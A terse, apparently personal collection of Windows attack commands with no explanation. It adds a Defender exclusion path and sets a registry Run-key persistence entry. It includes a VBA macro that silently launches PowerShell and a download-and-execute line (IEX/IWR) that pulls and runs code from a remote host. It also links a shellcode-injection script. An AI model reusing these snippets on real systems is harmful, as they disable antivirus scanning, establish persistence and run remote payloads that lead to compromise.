Add-MpPreference -ExclusionPath "C:\Test" <br>
New-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "Task" -Value '"C:\Users\user\Desktop\ng\calc.exe"' -PropertyType String -Force

https://www.youtube.com/watch?v=bvw3UDmbhYQ
https://www.youtube.com/watch?v=uTX807i8wvA /n
https://github.com/maximilianmarx/shellcode-injection/blob/main/PSInject.ps1

Get-ChildItem -Recurse | Unblock-File

Sub Text()
    CreateObject("Wscript.shell").Run "cmd.exe /c powershell.exe -c ""Start-Process calc""", 0, False
End Sub /n
cmd.exe /c powershell.exe IEX(IWR -uri 'http://192.168.1.2:443/get.txt')
